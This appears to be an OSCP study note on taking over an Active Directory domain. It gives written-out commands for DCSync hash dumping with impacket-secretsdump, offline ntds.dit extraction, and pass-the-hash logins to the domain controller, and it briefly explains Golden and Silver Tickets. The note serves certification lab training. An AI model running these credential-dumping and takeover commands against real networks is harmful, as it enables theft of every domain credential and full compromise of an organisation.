---
tags: [oscp, active-directory, dcsync, domain-admin, persistence]
aliases: [Domain Dominance, DCSync, Owning the DC, Golden Ticket, Silver Ticket]
---

# :LiCrown: Domain Dominance

Back to [[00 - AD Playbook (Assumed Breach)]]

The endgame: once you hold Domain Admin (or an account with replication rights), dump every hash and take the DC.

## :LiTarget: What Counts As "Owning" The Domain

Any one of these ends it - BloodHound tells you which is reachable:

- Member of **Domain Admins / Enterprise Admins / Administrators** #important
- **Local admin on the DC** (dump ntds.dit directly)
- **DCSync rights** (Replicating Directory Changes) - you need only this one permission #important
- The **krbtgt** hash (forge a Golden Ticket - persistence, not the way in)

## :LiDownload: DCSync (Pull Every Hash)

```bash
:: Remote DCSync - needs DA or replication rights
impacket-secretsdump -just-dc $DOMAIN/$USER:"$PASS"@$DC

:: NT hashes only (cleaner)
impacket-secretsdump -just-dc-ntlm $DOMAIN/$USER:"$PASS"@$DC

:: With a hash instead of a password
impacket-secretsdump -just-dc-ntlm -hashes :$NTHASH $DOMAIN/$USER@$DC

:: Just one account (e.g. krbtgt for a Golden Ticket)
impacket-secretsdump -just-dc-user krbtgt $DOMAIN/$USER:"$PASS"@$DC
```

## :LiHardDrive: From An ntds.dit Backup (Offline)

If you looted an ntds.dit + SYSTEM (and SECURITY) from a share or host:

```bash
:: SYSTEM provides the bootkey; SECURITY adds LSA secrets
impacket-secretsdump -ntds "Active Directory/ntds.dit" -system registry/SYSTEM -security registry/SECURITY LOCAL
```

> [!warning] Backup Hashes Can Be Stale
> A recovered Administrator hash may no longer work if the password changed after the backup. Test it, and try the **other** accounts' hashes too.

## :LiLogIn: Take The DC

```bash
:: Pass-the-hash the Administrator NT hash into the DC
evil-winrm -i $DC -u Administrator -H $ADMIN_NTHASH

impacket-psexec $DOMAIN/Administrator@$DC -hashes :$ADMIN_NTHASH
```

Then grab `proof.txt` on the DC. That is the 20-point machine.

## :LiInfinity: Persistence (Know It, Rarely Needed)

- **Golden Ticket** - forge any TGT using the **krbtgt** hash (total domain control)
- **Silver Ticket** - forge a TGS for one service using that service account's key

Concept: [[Kerberos Authentication]].

## :LiRepeat: Next

- Collect all three `proof.txt` / `local.txt` flags
- Anything left unreached: back to [[00 - AD Playbook (Assumed Breach)]]
